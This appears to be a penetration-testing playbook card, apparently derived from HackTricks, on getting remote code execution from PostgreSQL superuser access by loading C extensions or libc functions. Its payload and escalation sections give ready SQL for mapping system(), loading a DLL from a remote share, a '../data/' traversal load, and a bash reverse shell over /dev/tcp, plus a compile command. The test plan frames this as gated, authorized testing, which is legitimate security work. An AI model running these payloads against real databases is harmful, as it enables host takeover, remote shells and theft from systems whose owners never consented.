# PostgreSQL RCE via C Extensions / UDF

`pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-extensions.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-extensions.md)

> An authenticated PostgreSQL superuser (often reached via SQLi) can load a C shared library as a user-defined function to run arbitrary OS commands, bypassing modern library-directory restrictions with large objects and CREATE FUNCTION path traversal.

## Fire when you see (fingerprints)
- PostgreSQL backend reachable with superuser privileges (direct creds or stacked-query SQLi)
- SELECT version() reveals major version to match library ABI (e.g. 'PostgreSQL 9.6.3 on x86_64-pc-linux-gnu')
- CREATE FUNCTION ... LANGUAGE C permitted for the current role
- Error 'incompatible library ... missing magic block / PG_MODULE_MAGIC' indicates >=8.2 hardening
- Writable data directory via large objects (lo_import/lo_export, pg_largeobject)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a PostgreSQL backend reachable as **superuser** — direct in-scope creds or a stacked-query SQLi that reaches PG; run `SELECT version()` + `SELECT current_setting('is_superuser')` · *expect:* banner like `PostgreSQL 9.6.3 on x86_64-pc-linux-gnu` **and** `is_superuser=on` · *→* pass: P1 · fail: non-superuser → C-extension path closed (try the languages card / privesc), stop.
- [P0.2] controlled target only (your own/in-scope test DB); proxy on; **operator fires** each stacked query; capture baseline injection point + clean `version()`. Floor: this is native-code RCE on the DB host — benign commands only, **no reverse shell without explicit operator go**, clean up artifacts after.

**P1 · Surface mapping**
- [P1.1] record exact **major version + arch** from `version()` — pins the ABI the `.so`/`.dll` must be compiled against (a 9.6.x server needs a 9.6 build).
- [P1.2] test the write primitive: `lo_import`/`lo_export` + `pg_largeobject` access, and `SHOW data_directory` — needed for the hardened-build `../data/` traversal-load path.
- [P1.3] map platform from the banner (Linux vs Windows) — selects the libc `system()` path vs the DLL/DllMain path.

**P2 · Detection probes**
- [P2.1] *do:* the libc-map line from Payloads (`CREATE FUNCTION system(cstring) ... libc.so.6,'system' LANGUAGE 'c'`) — pre-8.2 direct test · *expect:* function created, no error = unhardened · *→* pass: P3.1 · fail (error): P2.2.
- [P2.2] *do:* read the create-function error · *expect:* `ERROR: incompatible library "…libc.so.6": missing magic block` + `HINT: Extension libraries are required to use the PG_MODULE_MAGIC macro.` = 8.2+ hardening, a compiled magic-block library is required · *→* pass: P3.2.
- [P2.3] *do:* probe the lib-dir lockdown — `CREATE FUNCTION ... AS '/tmp/x.so'` · *expect:* newest builds refuse loads outside `/var/lib/postgresql/<v>/lib` (or `…\PostgreSQL\<v>\lib`), forcing large-object write + `../data/` traversal · *→* pass: P3.2 traversal branch · fail: direct path still loads.

**P3 · Confirmation**
- [P3.1] *do (unhardened/libc):* after P2.1, `SELECT system('id')` · *expect:* return/output showing the command ran as the postgres service account · *→* pass: P4. Floor: `id`/`hostname` only.
- [P3.2] *do (8.2+/traversal):* compile `pg_exec.c` with the magic block against the pinned major version (gcc line in Payloads), upload the `.so`/`.dll` via large objects to a writable path (`big-binary-files-upload-postgresql.md`), `CREATE FUNCTION sys(cstring)...`, `SELECT sys('id')` · *expect:* benign output = native code exec on a hardened server confirmed · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* prove exec with one OOB marker — `SELECT sys('nslookup $(hostname).<your-collab>.oast')` (or `id`) · *expect:* DNS hit in your collaborator carrying the hostname · *→* **one-record proof of RCE, STOP for the finding.** Floor: benign marker only.
- [P4.2] *do:* arbitrary FS read via mapped libc `open`/`read`/`close` (or the base64 `write_to_file`/read helper) — read a single **marker file you placed** · *expect:* file bytes returned · *→* demonstrates FS read; do not touch third-party secrets.
- [P4.3] *do (Windows):* load a DLL whose payload is a benign marker/write (DllMain fires on load — no `SELECT` needed), `CREATE FUNCTION ... AS '\\host\share\poc.dll'` · *expect:* benign marker/callback = load-time exec · *→* ceiling. Floor: ⛔ no reverse-shell DllMain on prod without operator go.

**P5 · Escalation & chaining**
- [P5.1] *do (operator-gated):* reverse shell / full OS foothold as the postgres account — staged **only** with explicit operator approval on a controlled host; otherwise the P4.1 benign-command proof IS the demonstrated ceiling · floor: ⛔ no reverse shell / lateral movement against production.
- [P5.2] chain: the superuser foothold here almost always arrives via **stacked-query SQLi** (pivot: SQLi card = entry, this card = payload); cross-ref `big-binary-files-upload-postgresql.md` (the large-object upload feeding P2.3/P3.2) and `rce-with-postgresql-languages.md` (alternate RCE when `LANGUAGE C` is blocked but an untrusted PL is present).

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline `version()`+`is_superuser`, the CREATE FUNCTION request, the benign `SELECT sys('id')` / OOB-callback (before/after), raw req/resp, collaborator-log screenshot; record the cleanup (`DROP FUNCTION` + `lo_unlink`). Run the 8-gate. Severity = **demonstrated ceiling** (benign command exec on the DB host = Critical RCE); do not inflate with an un-fired reverse shell. Note which branch landed (libc / compiled / traversal) and the exact version.

**P7 · Write-back**
- record confirmed / refuted (non-superuser, lib-dir lockdown with no writable data dir, version mismatch) / blocked-by-control + evidence ref to this card's `## Live results` and engagement memory; note version + landing branch. Refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a unique-token OOB callback (e.g. `SELECT sys('nslookup <token>.<collab>.oast')`) from the DB host, OR benign read-only command output matched against the per-OS set, appearing ONLY after the malicious `CREATE FUNCTION` + `SELECT` and not in the clean baseline. Native code exec as the postgres service account — never a planted table row, never a data dump.
- **Success shapes:** Linux pre-8.2 direct libc map (`...libc.so.6,'system'` → `SELECT system('id')` → `uid=`/`gid=`); 8.2+ compiled magic-block `.so` (major-version + arch matched) loaded by path → `SELECT sys('id')`; newest-build lib-dir lockdown bypassed by large-object write + `../data/` traversal load; Windows DLL via `CREATE FUNCTION` where DllMain fires on LOAD (no `SELECT` needed) → benign marker/OOB callback (the `.dll` extension is auto-appended). The magic-block error (`missing magic block` / `PG_MODULE_MAGIC` HINT) is the 8.2+ fingerprint, not a negative. A shape missing here (e.g. Windows load-time exec) is not a refute.
- **Benign proof (floor):** read-only marker only — `id`/`hostname` or one unique OOB token; a single operator-placed marker file for the mapped `open`/`read`/`write` FS primitive; never touch third-party secrets. ⛔ no reverse shell / DllMain callback / lateral movement on production without explicit operator go. Record cleanup (`DROP FUNCTION` + `lo_unlink`). Stop at the first proof.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — native code execution on the DB host. The superuser requirement and the stacked-query-SQLi entry are recorded as precondition, not folded into the band; do not inflate with an un-fired reverse shell.
- **Fallback:** clean deterministic oracle (OOB token callback or benign per-OS command output).

**Dedup:** per-input · key = each PostgreSQL foothold (host + the stacked-query SQLi entry / credentialed superuser role) reaching native code exec — landing branch {libc | compiled-magic | traversal | Windows-DLL} + exact major version recorded, not a separate finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Run SELECT version() to get exact major version and platform/arch
- Attempt CREATE FUNCTION system(cstring) from libc to test pre-8.2 direct path
- Observe magic-block error to confirm 8.2+ and need for compiled/magic library
- Check superuser status and ability to write files via large objects


## Exploitation
- Pre-8.2: CREATE FUNCTION system(cstring) RETURNS integer AS '/lib/x86_64-linux-gnu/libc.so.6','system' LANGUAGE 'c' STRICT; then SELECT system('cmd')
- Also map open/write/close from libc to build arbitrary file write (plpgsql write_to_file helper decoding base64)
- 8.2+: compile a custom C extension with PG_MODULE_MAGIC against the matching major version, upload, CREATE FUNCTION pointing at it, SELECT to execute
- Windows: load a DLL; code can live in DllMain so merely loading the DLL (CREATE FUNCTION) fires the reverse shell with no SELECT needed
- Newest versions: library loads restricted to secured lib dirs, but write binary to data dir via large objects then CREATE FUNCTION '../data/poc' uses directory traversal to load it


## Escalation
- system() command exec -> reverse shell: SELECT sys('bash -c "bash -i >& /dev/tcp/IP/PORT 0>&1"')
- Native code execution on the DB host as the postgres service account
- Windows reverse shell via WSAConnect/CreateProcessA in DLL


## Payloads
```
CREATE OR REPLACE FUNCTION system(cstring) RETURNS integer AS '/lib/x86_64-linux-gnu/libc.so.6','system' LANGUAGE 'c' STRICT;
CREATE FUNCTION sys(cstring) RETURNS int AS '/tmp/pg_exec.so','pg_exec' LANGUAGE C STRICT; SELECT sys('bash -c "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1"');
CREATE OR REPLACE FUNCTION remote_exec(text,integer) RETURNS void AS '\\10.10.10.10\shared\pgsql_exec.dll','pgsql_exec' LANGUAGE C STRICT; SELECT remote_exec('calc.exe',2);
create function connect_back(text,integer) returns void as '../data/poc','connect_back' language C strict; select connect_back('192.168.100.54',1234);
gcc -I$(pg_config --includedir-server) -shared -fPIC -o pg_exec.so pg_exec.c
```


## Tools
- Metasploit exploit/linux/postgres/postgres_payload
- Dionach pgexec (precompiled libs for many versions + automation)
- PolyUDF (MSVC project: eval/exec/cleanup, multiversion)
- pgpwn.c (srcincite extension generator)
- python poc.sql builder (large-object upload + lo_export + CREATE FUNCTION + connect_back automation)


## Notes
- Major versions must align between the compiled library and the server
- Magic block (PG_MODULE_MAGIC after including fmgr.h) mandatory since 8.2
- CREATE FUNCTION auto-appends .dll on Windows; do not include extension in path
- Windows DllMain-based payload executes on load, so the dummy function never needs to be called
- db cleanup: lo_unlink + DROP FUNCTION


## Related
- big-binary-files-upload-postgresql.md (uploading files/large objects into PostgreSQL)
- SQL Injection Double Uppercut (srcincite, data-dir traversal technique)
